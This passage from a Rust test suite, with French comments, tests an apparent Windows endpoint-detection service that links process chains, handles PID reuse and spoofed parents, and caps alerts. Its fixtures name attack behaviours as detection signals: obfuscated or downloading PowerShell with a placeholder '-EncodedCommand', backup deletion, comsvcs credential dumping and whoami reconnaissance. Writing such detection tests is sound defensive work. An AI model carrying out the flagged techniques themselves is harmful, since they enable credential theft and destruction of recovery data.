    assert!(arbre.alertes(&arbre.chaines()).is_empty(), "retour dans la liste après sa fin");
}

/// Suite de 4688 rejouée : cmd (PID 1111) lance pwsh, se termine ; le PID 1111 est repris par git, puis par grep, puis
/// par un autre grep. pwsh n'est jamais rattaché à grep, né après lui (motif observé : « grep → pwsh », « tail → bash »).
/// Deux lanceurs : l'Explorateur, racine (seul un lien faux réunirait pwsh et grep : aucune alerte), puis un outil qui
/// n'est pas une racine (D-13 : cmd repris garde sa place, pwsh et grep sont deux branches réelles de la chaîne de
/// l'outil, comme avec deux PID distincts : une alerte de score 12, jamais par un lien grep → pwsh)
#[test]
fn t1_parent_ne_apres_l_enfant_ecarte() {
    let explorateur = format!(r"{}\explorer.exe", crate::natif::dossier_windows());
    for (lanceur, chemins, alertes) in [("explorer", vec![(100, explorateur.as_str())], vec![]), ("outil", vec![], vec![("CHA-001".to_string(), 12)])] {
        let mut arbre = arbre_avec_chemins(&[(100, lanceur, 4)], &chemins);
        arbre.creation(1111, Some(100), r"C:\W\System32\cmd.exe", Some("cmd /c x"));
        arbre.creation(2222, Some(1111), r"C:\P\pwsh.exe", Some("pwsh -c x"));
        arbre.creation(1111, Some(100), r"C:\G\git.exe", None);
        arbre.creation(1111, Some(100), r"C:\G\grep.exe", None);
        arbre.creation(1111, Some(100), r"C:\G\grep.exe", None);
        arbre.signaler(2222, 5, "PowerShell obscurci ou qui télécharge du code");
        arbre.signaler(1111, 7, "réseau : IP DIRECTE");
        let chaines = arbre.chaines();
        let resumes = chaines.iter().map(|c| c.resume.clone()).collect::<Vec<_>>();
        assert!(!resumes.iter().any(|r| r.contains("grep → pwsh")), "{lanceur} : {resumes:?}");
        assert!(resumes.iter().any(|r| r.contains("cmd → pwsh")), "{lanceur} : {resumes:?}");
        // pwsh sous cmd, grep sous le lanceur : parent relu nœud par nœud, pas seulement dans le résumé
        let noeuds = || chaines.iter().flat_map(|c| c.noeuds.iter());
        assert!(noeuds().any(|n| n.nom == "pwsh" && n.lien == "suivi" && n.profondeur > 0), "{lanceur}");
        assert!(noeuds().any(|n| n.nom == "cmd" && n.pid == 1111 && !n.vivant), "{lanceur}");
        let a = arbre.alertes(&chaines);
        assert_eq!(a.iter().map(|a| (a.regle.clone(), a.score)).collect::<Vec<_>>(), alertes, "{lanceur}");
    }
    // Heures de création du journal (TimeCreated) : même décision quand les 4688 arrivent dans le désordre
    let mut arbre = crate::chaines::Arbre::default();
    arbre.fixer_pid_service(PID_SERVICE_ESSAI);
    let t = 134_000_000_000_000_000u64;
    arbre.creation_a(100, Some(4), r"C:\O\outil.exe", None, Some(t));
    arbre.creation_a(1111, Some(100), r"C:\G\grep.exe", None, Some(t + 50_000_000));
    arbre.creation_a(2222, Some(1111), r"C:\P\pwsh.exe", None, Some(t + 10_000_000));
    arbre.signaler(2222, 5, "a");
    arbre.signaler(1111, 7, "b");
    assert!(arbre.alertes(&arbre.chaines()).is_empty(), "parent né après l'enfant");
}

/// Parent terminé avant la création de l'enfant (sa création manque, l'enfant n'est vu que par la liste) : l'enfant est
/// sa propre racine
#[test]
fn t1_parent_mort_avant_l_enfant_ecarte() {
    let mut arbre = arbre_avec_chemins(&[(100, "outil", 4), (500, "MpCmdRun", 100)], &[]);
    arbre.maj(&liste_t1(&[(100, "outil", 4)]));
    arbre.maj(&liste_t1(&[(100, "outil", 4), (600, "pwsh", 500)]));
    arbre.signaler(500, 7, "a");
    arbre.signaler(600, 5, "b");
    let chaines = arbre.chaines();
    assert!(!chaines.iter().any(|c| c.resume.contains("MpCmdRun → pwsh")));
    assert!(arbre.alertes(&chaines).is_empty());
    // Parent bref connu par son seul 4688 (jamais dans une liste) : absent des listes suivantes, il est terminé ; un
    // enfant vu ensuite par la liste avec son PID pour parent n'est pas le sien
    let mut arbre = arbre_avec_chemins(&[(100, "outil", 4)], &[]);
    arbre.creation(500, Some(100), r"C:\W\cmd.exe", None);
    arbre.maj(&liste_t1(&[(100, "outil", 4)]));
    arbre.maj(&liste_t1(&[(100, "outil", 4)]));
    arbre.maj(&liste_t1(&[(100, "outil", 4), (600, "pwsh", 500)]));
    arbre.signaler(500, 7, "a");
    arbre.signaler(600, 5, "b");
    assert!(arbre.alertes(&arbre.chaines()).is_empty(), "parent connu par son 4688, terminé avant l'enfant");
    // Parent vivant à la création de l'enfant (même liste) : la chaîne reste
    let mut arbre = arbre_avec_chemins(&[(100, "outil", 4), (500, "MpCmdRun", 100), (600, "pwsh", 500)], &[]);
    arbre.signaler(500, 7, "a");
    arbre.signaler(600, 5, "b");
    assert_eq!(arbre.alertes(&arbre.chaines()).len(), 1);
}

/// Programmes lancés par le service (auditpol, icacls, powershell et leurs conhost) : hors chaîne, leurs signaux ne
/// comptent pas. Le service est reconnu par son propre PID (celui du processus qui tourne), jamais par un nom. Puis le
/// PID d'auditpol est repris par un vrai programme de l'utilisateur : sa chaîne ne remonte pas au service
#[test]
fn t1_descendants_du_service_hors_chaine() {
    let service = PID_SERVICE_ESSAI;
    let sys = format!(r"{}\System32", crate::natif::dossier_windows());
    let (auditpol, icacls, powershell) = (format!(r"{sys}\auditpol.exe"), format!(r"{sys}\icacls.exe"), format!(r"{sys}\WindowsPowerShell\v1.0\powershell.exe"));
    let mut arbre = arbre_avec_chemins(&[(100, "outil", 4), (service, "deR4TizerSvc", 50), (700, "auditpol", service), (701, "conhost", 700),
        (710, "icacls", service), (720, "powershell", service)], &[(700, &auditpol), (710, &icacls), (720, &powershell)]);
    arbre.signaler(700, 7, "a");
    arbre.signaler(701, 5, "b");
    arbre.signaler(710, 5, "c");
    arbre.signaler(720, 5, "PowerShell obscurci ou qui télécharge du code");
    arbre.signaler(service, 5, "d");
    let chaines = arbre.chaines();
    assert!(chaines.is_empty(), "{:?}", chaines.iter().map(|c| c.resume.clone()).collect::<Vec<_>>());
    assert!(arbre.alertes(&chaines).is_empty());
    // auditpol et conhost se terminent ; le PID 700 est repris par pwsh (lancé par l'outil de l'utilisateur), qui lance git
    arbre.maj(&liste_t1(&[(100, "outil", 4), (service, "deR4TizerSvc", 50)]));
    arbre.maj(&liste_t1(&[(100, "outil", 4), (service, "deR4TizerSvc", 50)]));
    arbre.creation(700, Some(100), r"C:\P\pwsh.exe", None);
    arbre.creation(702, Some(700), r"C:\G\git.exe", None);
    arbre.signaler(700, 7, "e");
    arbre.signaler(702, 5, "f");
    let chaines = arbre.chaines();
    assert_eq!(chaines.len(), 1);
    assert!(!chaines[0].resume.contains("deR4TizerSvc") && chaines[0].resume.contains("outil → pwsh → git"), "{}", chaines[0].resume);
    assert_eq!(arbre.alertes(&chaines).len(), 1);
}

/// Revue de #282 (2) : un administrateur qui crée un processus avec le service pour parent (T1134.004) ne le sort pas des
/// chaînes : un enfant du service qui n'est pas l'un de ses programmes (chemin exact sous System32) reste dans les
/// chaînes, signalé (parent usurpé probable) ; un auditpol du même nom hors de System32 aussi ; chemin inconnu : dans
/// les chaînes, sans signal
#[test]
fn t1_enfant_du_service_usurpe_signale() {
    let service = PID_SERVICE_ESSAI;
    let mut arbre = arbre_avec_chemins(&[(service, "deR4TizerSvc", 50)], &[]);
    arbre.creation(800, Some(service), r"C:\Users\Public\outil.exe", None);
    arbre.creation(801, Some(800), r"C:\W\System32\whoami.exe", None);
    arbre.signaler(801, 7, "reconnaissance");
    let chaines = arbre.chaines();
    assert_eq!(chaines.len(), 1);
    assert!(chaines[0].noeuds.iter().any(|n| n.pid == 800 && n.raisons.contains("parent usurpé")), "{}", chaines[0].resume);
    let a = arbre.alertes(&chaines);
    assert_eq!(a.len(), 1);
    assert!(a[0].mitre.contains("T1134.004"));
    arbre.creation(810, Some(service), r"C:\Temp\auditpol.exe", None);
    assert!(arbre.chaines().iter().any(|c| c.noeuds.iter().any(|n| n.pid == 810)), "même nom, autre dossier : pas un programme du service");
    let mut arbre = arbre_avec_chemins(&[(service, "deR4TizerSvc", 50), (820, "inconnu", service)], &[]);
    arbre.signaler(820, 5, "a");
    assert_eq!(arbre.chaines().len(), 1, "chemin inconnu : reste dans les chaînes");
    assert!(!arbre.chaines()[0].noeuds[0].raisons.contains("parent usurpé"));
    let windows = crate::natif::dossier_windows();
    assert!(crate::chaines::programme_du_service(&format!(r"{windows}\SYSTEM32\WevtUtil.exe"), &windows));
    assert!(!crate::chaines::programme_du_service(&format!(r"{windows}\Temp\wevtutil.exe"), &windows));
    assert!(!crate::chaines::programme_du_service("", &windows));
}

/// Motif observé (cause principale) : un outil de développement lance des centaines de fois `cmd /c … pwsh
/// -EncodedCommand …` sous le même parent ; chaque lancement lève PRC-002 et s'ajoutait à la même chaîne, dont le score
/// montait sans fin (une alerte Critique toutes les quelques secondes). Le même comportement répété au même endroit de
/// la chaîne compte une fois ; une alerte au plus par niveau, trois au plus par chaîne et par heure, le surplus compté
#[test]
fn t1_comportement_repete_sous_le_meme_parent() {
    let (chaines, score, alertes) = scenario_comportement_repete(None);
    assert_eq!(chaines, 1);
    assert_eq!(score, 12, "répétitions comptées une fois");
    assert_eq!(alertes, 1, "une seule alerte pour 200 répétitions");
}

/// Scénario de `t1_comportement_repete_sous_le_meme_parent` : nombre de chaînes, score de la première, alertes levées ;
/// `service` : PID du service à la place de `PID_SERVICE_ESSAI`
fn scenario_comportement_repete(service: Option<u32>) -> (usize, i32, usize) {
    let mut arbre = arbre_avec_chemins(&[(100, "outil", 4), (110, "outil", 100)], &[]);
    if let Some(s) = service {
        arbre.fixer_pid_service(s);
    }
    arbre.signaler_code(110, 2, "réseau : IP DIRECTE (aucune requête DNS)", &[], "RES-002#ip-directe");
    let mut alertes = 0;
    for i in 0..200u32 {
        let (cmd, pwsh) = (1000 + 2 * i, 1001 + 2 * i);
        arbre.creation(cmd, Some(110), r"C:\W\System32\cmd.exe", Some("cmd /d /s /c chcp 65001 & pwsh -NoProfile -EncodedCommand QQBB"));
        arbre.creation(pwsh, Some(cmd), r"C:\P\pwsh.exe", Some("pwsh -NoProfile -NonInteractive -EncodedCommand QQBB"));
        arbre.signaler_code(cmd, 5, &format!("PowerShell obscurci ou qui télécharge du code : cmd {i}"), &[], "PRC-002#PRC-002:obscurci");
        arbre.signaler_code(pwsh, 5, &format!("PowerShell obscurci ou qui télécharge du code : pwsh {i}"), &[], "PRC-002#PRC-002:obscurci");
        alertes += arbre.alertes(&arbre.chaines()).len();
    }
    let chaines = arbre.chaines();
    (chaines.len(), chaines.first().map(|c| c.score).unwrap_or(0), alertes)
}

/// Cause de l'échec instable de `t1_comportement_repete_sous_le_meme_parent` (run 45366147827, « left: 2, right: 1 » sur
/// le nombre de chaînes) : le service est reconnu par son PID, et dans les tests ce PID était celui du processus de test.
/// Quand il tombe sur un `cmd` du scénario (PID pair multiple de 4 entre 1000 et 1396, comme un PID Windows), ce `cmd`
/// est pris pour le service : son enfant `pwsh` devient sa propre tête (parent usurpé), deuxième chaîne. Le scénario
/// tourne donc avec un PID de service fixé hors de ses PID ; le même scénario avec le PID en collision donne bien deux
/// chaînes, ce qui prouve la cause
#[test]
fn t1_scenario_independant_du_pid_du_processus_de_test() {
    assert_eq!(scenario_comportement_repete(None).0, 1, "service fixé hors du scénario : une chaîne");
    assert_eq!(scenario_comportement_repete(Some(1236)).0, 2, "PID du service en collision avec un cmd du scénario : l'échec vu en CI");
}

/// Plafond : une chaîne qui gagne sans cesse des comportements nouveaux lève trois alertes CHA-001 au plus par heure ;
/// les suivantes sont comptées (surplus publié dans mesures.json), jamais perdues sans trace
#[test]
fn t1_plafond_par_chaine_et_par_heure() {
    let mut arbre = arbre_de_test();
    arbre.signaler(300, 5, "PowerShell obscurci ou qui télécharge du code");
    let mut alertes = 0;
    for i in 0..10 {
        arbre.signaler(400, 7, &format!("comportement {i}"));
        alertes += arbre.alertes(&arbre.chaines()).len();
    }
    assert_eq!(alertes, crate::chaines::PLAFOND_ALERTES_PAR_HEURE as usize);
    assert_eq!(arbre.alertes_plafonnees(), 10 - crate::chaines::PLAFOND_ALERTES_PAR_HEURE as u64);
    // Revue de #282 (1) : au-delà du plafond, une alerte qui apporte du nouveau passe toujours (comptée à part) : signal
    // fort (suppression des sauvegardes) puis technique ATT&CK nouvelle ; la même technique ensuite : retenue
    arbre.signaler_code(400, 9, "suppression des sauvegardes", &["T1490".to_string()], "PRC-005#PRC-005");
    assert_eq!(arbre.alertes(&arbre.chaines()).len(), 1, "signal fort");
    arbre.signaler_code(300, 2, "nouvelle technique", &["T1003.001".to_string()], "PRC-003#comsvcs");
    assert_eq!(arbre.alertes(&arbre.chaines()).len(), 1, "technique nouvelle");
    arbre.signaler_code(400, 2, "même technique", &["T1003.001".to_string()], "X");
    assert!(arbre.alertes(&arbre.chaines()).is_empty(), "rien de nouveau : retenue");
    assert_eq!(arbre.alertes_hors_plafond(), 2);
    for (code, fort) in [("PRC-005#PRC-005", true), ("PRC-001#x", true), ("LEU-002#x", true), ("PRC-003#comsvcs", true), ("PRC-002#PRC-002:obscurci", false), ("", false)] {
        assert_eq!(crate::chaines::signal_fort(code), fort, "{code}");
    }
}

/// T-3 : l'entité d'incident d'une chaîne est son programme de tête (PID et heure de création), pas le texte de la chaîne :
/// une chaîne qui grossit reste un seul incident ; une autre chaîne fait un autre incident
#[test]
fn t3_entite_stable_quand_la_chaine_grossit() {
    let mut arbre = arbre_de_test();
    arbre.signaler(300, 5, "PowerShell obscurci ou qui télécharge du code");
    arbre.signaler(400, 7, "connexion vers une adresse inconnue");
    let a1 = arbre.alertes(&arbre.chaines());
    arbre.creation(450, Some(400), r"C:\W\System32\whoami.exe", None);
    arbre.signaler(450, 3, "reconnaissance");
    let a2 = arbre.alertes(&arbre.chaines());
    assert_eq!((a1.len(), a2.len()), (1, 1));
    assert_ne!(a1[0].destination, a2[0].destination, "le texte de la chaîne a changé");
    assert_eq!(crate::incidents::entite(&a1[0]), crate::incidents::entite(&a2[0]));
    let mut autre = arbre_avec_chemins(&[(100, "explorer", 4), (900, "cmd", 100), (901, "powershell", 900)],
        &[(100, &format!(r"{}\explorer.exe", crate::natif::dossier_windows()))]);
    autre.signaler(900, 5, "a");
    autre.signaler(901, 7, "b");
    let a3 = autre.alertes(&autre.chaines());
    assert_ne!(crate::incidents::entite(&a1[0]), crate::incidents::entite(&a3[0]));
    // Chronologie : les événements du programme de tête sont rattachés (par le nom, signalé comme tel)
    let i = crate::incidents::IncidentSuivi { entite: crate::incidents::entite(&a1[0]), ..Default::default() };
    assert!(i.entite.starts_with("chaine:cmd#200@"), "{}", i.entite);
    let ev = |p: &str| crate::siem::Evenement { processus: p.into(), source: "processus".into(), ..Default::default() };
    assert_eq!(crate::incidents::lien(&i, &ev("cmd.exe")), Some(crate::incidents::Lien::ParNom));
    assert_eq!(crate::incidents::lien(&i, &ev("powershell.exe")), None);
    // Tête au chemin connu : entité « programme: » (même incident que les autres alertes de ce programme)
    let mut avec_chemin = arbre_avec_chemins(&[(100, "explorer", 4), (200, "outil", 100), (300, "powershell", 200), (400, "certutil", 300)],
        &[(100, &format!(r"{}\explorer.exe", crate::natif::dossier_windows()))]);
    avec_chemin.completer(200, r"C:\O\outil.exe", None);
    avec_chemin.signaler(300, 5, "a");
    avec_chemin.signaler(400, 7, "b");
    let a4 = avec_chemin.alertes(&avec_chemin.chaines());
    assert_eq!(crate::incidents::entite(&a4[0]), r"programme:c:\o\outil.exe");
    // Revue de #282 (3) : tête générique (interpréteur ou lanceur) au chemin connu : PID et heure de création, jamais le
    // chemin seul (deux chaînes sans lien qui partent de cmd.exe font deux incidents)
    let entite_cmd = |pid: u32| {
        let mut a = arbre_avec_chemins(&[(100, "explorer", 4), (pid, "cmd", 100), (pid + 1, "powershell", pid)],
            &[(100, &format!(r"{}\explorer.exe", crate::natif::dossier_windows()))]);
        a.completer(pid, r"C:\W\System32\cmd.exe", None);
        a.signaler(pid, 5, "a");
        a.signaler(pid + 1, 7, "b");
        crate::incidents::entite(&a.alertes(&a.chaines())[0])
    };
    let (e1, e2) = (entite_cmd(200), entite_cmd(600));
    assert!(e1.starts_with("chaine:cmd#200@") && e2.starts_with("chaine:cmd#600@"), "{e1} {e2}");
}

/// Bornes de `parent_vivait` : né à la même heure que l'enfant (oui), une unité après (non), vu terminé avant la création
/// de l'enfant (non), à l'heure même de sa fin (oui) ; parent vu d'abord par la liste : marge de 10 s, pas au-delà
#[test]
fn t1_parent_vivait_bornes() {
    use crate::chaines::parent_vivait;
    let t = 1_000_000_000u64;
    assert!(parent_vivait(t, true, None, t));
    assert!(!parent_vivait(t + 1, true, None, t));
    assert!(parent_vivait(t, true, Some(t + 5), t + 5));
    assert!(!parent_vivait(t, true, Some(t + 5), t + 6));
    assert!(parent_vivait(t + 100_000_000, false, None, t));
    assert!(!parent_vivait(t + 100_000_001, false, None, t));
}

/// Signal sur un PID inconnu de l'arbre (ni nom ni chemin) : pas de chaîne « PID 3333 » publiée
#[test]
fn t1_chaine_sans_nom_non_publiee() {
    let mut arbre = arbre_de_test();
    arbre.signaler(3333, 5, "PowerShell obscurci ou qui télécharge du code");
    assert!(arbre.chaines().is_empty());
}

/// Heure de création d'un 4688 (TimeCreated SystemTime, au 100 ns près) : parseur sans panique
#[test]
fn t1_heure_4688() {
    use crate::chaines::heure_4688;
    let xml = "<Event><System><EventID>4688</EventID><TimeCreated SystemTime='2020-01-02T03:04:05.1234567Z'/></System></Event>";
    let attendu = (crate::commun::secondes_utc("2020-01-02T03:04:05Z").unwrap() as u64 + 11_644_473_600) * 10_000_000 + 1_234_567;
    assert_eq!(heure_4688(xml), Some(attendu));
    assert_eq!(heure_4688(&xml.replace(".1234567", "")), Some(attendu - 1_234_567), "sans fraction");
    assert_eq!(heure_4688(&xml.replace(".1234567", ".5")), Some(attendu - 1_234_567 + 5_000_000), "fraction courte");
    assert_eq!(heure_4688(&xml.replace('\'', "\"")), Some(attendu), "guillemets doubles");
    for faux in ["", "<TimeCreated/>", "<TimeCreated SystemTime='2020-13-02T03:04:05Z'/>", "<TimeCreated SystemTime='x'/>",
        "<TimeCreated SystemTime='2020-01-02T03:04:05.12345678901Z'/>", "<TimeCreated SystemTime='2020-01-02T03:04:05.1é3Z'/>", "SystemTime='2020"] {
        assert_eq!(heure_4688(faux), None, "{faux}");
    }
    crate::tests::torturer_texte(xml, &mut |s| { let _ = heure_4688(s); });
}

/// Heures de création exactes : un PID repris par un processus de même nom est reconnu (heures différentes), un 4688 en
/// double (même heure) ne l'est pas, un 4688 en retard d'un ancien processus n'écrase jamais l'entrée plus récente
#[test]
fn t1_creation_heures_exactes() {
    let t = 134_000_000_000_000_000u64;
    let mut arbre = crate::chaines::Arbre::default();
    arbre.fixer_pid_service(PID_SERVICE_ESSAI);
    arbre.creation_a(100, Some(4), r"C:\O\outil.exe", None, Some(t));
    arbre.creation_a(300, Some(100), r"C:\P\pwsh.exe", None, Some(t + 1));
    arbre.signaler(300, 7, "a");
    arbre.creation_a(300, Some(100), r"C:\P\pwsh.exe", None, Some(t + 1));
    arbre.signaler(300, 7, "b");
    assert_eq!(arbre.chaines()[0].score, 14, "même 4688 lu deux fois : même processus");
    arbre.creation_a(300, Some(100), r"C:\P\pwsh.exe", None, Some(t + 9));
    assert!(arbre.chaines().is_empty(), "même nom, autre heure : PID repris, signaux effacés");
    arbre.signaler(300, 7, "c");
    arbre.creation_a(300, Some(100), r"C:\W\cmd.exe", None, Some(t + 5));
    assert_eq!(arbre.chaines()[0].noeuds.last().map(|n| n.nom.clone()), Some("pwsh".into()), "4688 en retard d'un ancien processus ignoré");
}

// ------------------------------------------------------------ CHA-001 : mémoire des chaînes (audit du 2026-11-29, D-13 à D-15)

/// Heure présente en FILETIME : les heures de naissance des tests D-13 en sont proches, car l'heure d'un signal est celle
/// de son rattachement (D1)
fn maintenant_ft() -> u64 {
    crate::commun::filetime(std::time::SystemTime::now())
}

/// Suite des noms et score de la chaîne qui contient ce processus nommé (`None` : aucune)
fn chaine_de(arbre: &crate::chaines::Arbre, nom: &str) -> Option<(String, i32)> {
    arbre.chaines().into_iter().find(|c| c.noeuds.iter().any(|n| n.nom == nom)).map(|c| (c.resume, c.score))
}

/// D-13 : cmd (PID 200, signal 5) lance pwsh (PID 300, signal 5) et se termine ; un autre programme reprend le PID 200 ;
/// pwsh reçoit un troisième signal de 5. La chaîne garde son premier maillon (score 15, une alerte CHA-001) et le
/// repreneur n'y entre pas. Heures approchées (liste seule), puis heures exactes (4688)
#[test]
fn d13_ancetre_termine_garde_ses_signaux_pid_repris() {
    let explorateur = format!(r"{}\explorer.exe", crate::natif::dossier_windows());
    // Nés il y a une minute ; le repreneur, après les signaux
    let t = maintenant_ft() - 600_000_000;
    for exactes in [false, true] {
        let mut arbre = arbre_avec_chemins(&[(100, "explorer", 4)], &[(100, &explorateur)]);
        if exactes {
            arbre = crate::chaines::Arbre::default();
            arbre.fixer_pid_service(PID_SERVICE_ESSAI);
            arbre.creation_a(100, Some(4), &explorateur, None, Some(t));
            arbre.creation_a(200, Some(100), r"C:\W\System32\cmd.exe", None, Some(t + 10));
            arbre.creation_a(300, Some(200), r"C:\P\pwsh.exe", None, Some(t + 20));
            arbre.maj(&liste_t1(&[(100, "explorer", 4), (200, "cmd", 100), (300, "pwsh", 200)]));
        } else {
            arbre.maj(&liste_t1(&[(100, "explorer", 4), (200, "cmd", 100), (300, "pwsh", 200)]));
        }
        arbre.signaler(200, 5, "premier");
        arbre.signaler(300, 5, "deuxième");
        arbre.maj(&liste_t1(&[(100, "explorer", 4), (300, "pwsh", 200)]));
        if exactes {
            arbre.creation_a(200, Some(100), r"C:\W\notepad.exe", None, Some(maintenant_ft() + 10_000_000));
        }
        arbre.maj(&liste_t1(&[(100, "explorer", 4), (200, "notepad", 100), (300, "pwsh", 200)]));
        arbre.signaler(200, 7, "signal du repreneur");
        arbre.signaler(300, 5, "troisième");
        assert_eq!(chaine_de(&arbre, "pwsh"), Some(("cmd → pwsh".into(), 15)), "heures exactes : {exactes}");
        assert_eq!(chaine_de(&arbre, "notepad"), Some(("notepad".into(), 7)), "repreneur seul, heures exactes : {exactes}");
        let chaines = arbre.chaines();
        let c = chaines.iter().find(|c| c.racine == "cmd").expect("chaîne de cmd");
        let (cmd, pwsh) = (&c.noeuds[0], &c.noeuds[1]);
        assert_eq!((cmd.pid, cmd.vivant, cmd.fin_ft.is_some(), pwsh.pid, pwsh.vivant), (200, false, true, 300, true));
        assert_eq!(pwsh.lien, if exactes { "suivi" } else { "suivi-approche" });
        let a = arbre.alertes(&chaines);
        assert_eq!(a.iter().map(|a| (a.regle.as_str(), a.score, a.pid)).collect::<Vec<_>>(), [("CHA-001", 15, Some(300))]);
    }
}

/// D-13 : un maillon intermédiaire sans signal, dont le PID est repris deux fois, ne coupe pas la chaîne ; le maillon
/// du dessus, repris à son tour, non plus
#[test]
fn d13_maillon_sans_signal_repris_deux_fois() {
    let explorateur = format!(r"{}\explorer.exe", crate::natif::dossier_windows());
    let mut arbre = arbre_avec_chemins(&[(100, "explorer", 4), (200, "wscript", 100), (300, "cmd", 200), (400, "pwsh", 300)], &[(100, &explorateur)]);
    arbre.signaler(200, 5, "premier");
    arbre.maj(&liste_t1(&[(100, "explorer", 4), (200, "wscript", 100), (400, "pwsh", 300)]));
    arbre.maj(&liste_t1(&[(100, "explorer", 4), (200, "wscript", 100), (300, "a", 100), (400, "pwsh", 300)]));
    arbre.maj(&liste_t1(&[(100, "explorer", 4), (300, "b", 100), (400, "pwsh", 300)]));
    arbre.maj(&liste_t1(&[(100, "explorer", 4), (200, "c", 100), (300, "b", 100), (400, "pwsh", 300)]));
    arbre.signaler(400, 7, "second");
    assert_eq!(chaine_de(&arbre, "pwsh"), Some(("wscript → cmd → pwsh".into(), 12)));
    assert_eq!(arbre.alertes(&arbre.chaines()).len(), 1);
}

/// D-13, témoins de T-1 (déjà vrais avant le correctif, ils doivent le rester) : un enfant créé par le repreneur du PID
/// n'hérite pas des signaux de l'ancien porteur ; un processus terminé sans enfant perd les siens à la reprise
#[test]
fn d13_temoins_t1_repreneur_sans_heritage() {
    // Une minute plus tard : les signaux de l'ancien porteur sont posés avant la naissance du repreneur
    let t = maintenant_ft() + 600_000_000;
    let explorateur = format!(r"{}\explorer.exe", crate::natif::dossier_windows());
    let mut arbre = crate::chaines::Arbre::default();
    arbre.fixer_pid_service(PID_SERVICE_ESSAI);
    arbre.creation_a(100, Some(4), &explorateur, None, Some(t));
    arbre.creation_a(200, Some(100), r"C:\W\System32\cmd.exe", None, Some(t + 10));
    arbre.creation_a(300, Some(200), r"C:\P\pwsh.exe", None, Some(t + 20));
    arbre.signaler(200, 7, "ancien porteur");
    arbre.creation_a(200, Some(100), r"C:\G\git.exe", None, Some(t + 30));
    arbre.creation_a(400, Some(200), r"C:\G\ssh.exe", None, Some(t + 40));
    arbre.signaler(400, 7, "enfant du repreneur");
    assert_eq!(chaine_de(&arbre, "ssh"), Some(("git → ssh".into(), 7)));
    // Sans enfant : signaux effacés à la reprise
    arbre.creation_a(500, Some(100), r"C:\P\pwsh.exe", None, Some(t + 50));
    arbre.signaler(500, 7, "sans enfant");
    arbre.creation_a(500, Some(100), r"C:\P\pwsh.exe", None, Some(t + 60));
    assert!(arbre.chaines().iter().all(|c| c.noeuds.iter().all(|n| !n.raisons.contains("sans enfant"))));
    assert!(arbre.alertes(&arbre.chaines()).is_empty());
}

/// D-13 (D1) : PID encore dans l'arbre, avec un enfant suivi. Le signal posé après la création du repreneur (Sysmon, lu avant
/// son 4688) n'est celui ni de l'ancien porteur ni, faute de pouvoir l'attribuer, du repreneur ; celui posé avant reste à
/// l'ancien porteur
#[test]
fn d13_signal_du_repreneur_avant_son_4688() {
    let explorateur = format!(r"{}\explorer.exe", crate::natif::dossier_windows());
    let t = maintenant_ft() - 600_000_000;
    let mut arbre = crate::chaines::Arbre::default();
    arbre.fixer_pid_service(PID_SERVICE_ESSAI);
    arbre.creation_a(100, Some(4), &explorateur, None, Some(t));
    arbre.creation_a(200, Some(100), r"C:\W\System32\cmd.exe", None, Some(t + 10));
    arbre.creation_a(300, Some(200), r"C:\P\pwsh.exe", None, Some(t + 20));
    arbre.signaler(200, 5, "ancien porteur");
    std::thread::sleep(std::time::Duration::from_millis(30));
    let naissance = maintenant_ft();
    std::thread::sleep(std::time::Duration::from_millis(30));
    arbre.signaler(200, 7, "signal du repreneur");
    arbre.creation_a(200, Some(100), r"C:\G\git.exe", None, Some(naissance));
    arbre.signaler(300, 6, "enfant");
    assert_eq!(chaine_de(&arbre, "pwsh"), Some(("cmd → pwsh".into(), 11)), "ancien porteur : son seul signal");
    assert_eq!(chaine_de(&arbre, "git"), None, "repreneur : aucun signal");
    assert!(arbre.chaines().iter().all(|c| c.noeuds.iter().all(|n| !n.raisons.contains("signal du repreneur"))));
    assert_eq!(arbre.signaux_test(200), 0);
}

/// S13-01 : le nom du 4688 et celui de la liste suivent la même règle (« .exe » retiré sans la casse, rien d'autre) : un
/// programme « x.scr » ou « x.Exe » vivant, vu par les deux, n'est pas archivé, sa chaîne n'est pas coupée
#[test]
fn s13_01_meme_nom_dans_le_4688_et_la_liste() {
    use crate::natif::sans_exe;
    for (n, attendu) in [("x.exe", "x"), ("x.EXE", "x"), ("x.Exe", "x"), ("x.scr", "x.scr"), ("x.com", "x.com"), ("a.b.exe", "a.b"), ("x.exe.exe", "x.exe"),
                         (".exe", ""), ("exe", "exe"), ("", ""), ("é.eXe", "é"), ("xéxe", "xéxe"), ("éxe", "éxe")] {
        assert_eq!(sans_exe(n), attendu, "{n}");
    }
    crate::tests::torturer_texte("é.Exe", &mut |t| { let _ = sans_exe(t); });
    let explorateur = format!(r"{}\explorer.exe", crate::natif::dossier_windows());
    for fichier in ["x.scr", "x.Exe", "x.COM", "a.b.exe", "x"] {
        let nom = sans_exe(fichier);
        let t = maintenant_ft() - 100_000_000;
        let mut arbre = crate::chaines::Arbre::default();
        arbre.fixer_pid_service(PID_SERVICE_ESSAI);
        arbre.creation_a(100, Some(4), &explorateur, None, Some(t));
        arbre.creation_a(200, Some(100), &format!(r"C:\U\{fichier}"), None, Some(t + 10));
        arbre.creation_a(300, Some(200), r"C:\P\pwsh.exe", None, Some(t + 20));
        arbre.signaler(200, 5, "premier");
        arbre.signaler(300, 7, "second");
        let liste = liste_t1(&[(100, "explorer", 4), (200, nom, 100), (300, "pwsh", 200)]);
        // Aucune heure de création lue : la règle de nom suffit
        arbre.maj_avec(&liste, &|_| String::new(), &|_| None);
        arbre.maj_avec(&liste, &|_| String::new(), &|_| None);
        assert_eq!(arbre.anciens(), 0, "{fichier}");
        let chaines = arbre.chaines();
        assert_eq!(chaines.iter().map(|c| (c.resume.clone(), c.score)).collect::<Vec<_>>(), [(format!("{nom} → pwsh"), 12)], "{fichier}");
        assert!(chaines[0].noeuds.iter().all(|n| n.vivant && n.fin_ft.is_none()), "{fichier}");
        assert_eq!(arbre.alertes(&chaines).len(), 1, "{fichier}");
    }
}

/// S13-01 : nom ou parent différent entre le 4688 et la liste (programme élevé, parent choisi, nom court) : l'entrée à heure
/// exacte n'est archivée que si le porteur présent du PID est né après elle (ou n'est pas lu) ; sinon la liste corrige
/// l'entrée, qui garde ses signaux et son enfant
#[test]
fn s13_01_porteur_vivant_jamais_archive() {
    let explorateur = format!(r"{}\explorer.exe", crate::natif::dossier_windows());
    let t = maintenant_ft() - 600_000_000;
    let naissance = t + 10;
    for (nom, parent) in [("cmd", 150u32), ("CMD~1", 100), ("CMD~1", 150)] {
        for (lue, vivant) in [(Some(naissance), true), (Some(naissance - 50_000), true), (Some(naissance - 100_000_000), true),
                              (Some(naissance + 200_000), true),
                              (Some(naissance - 100_000_001), false), (Some(naissance + 200_001), false), (None, false)] {
            let mut arbre = crate::chaines::Arbre::default();
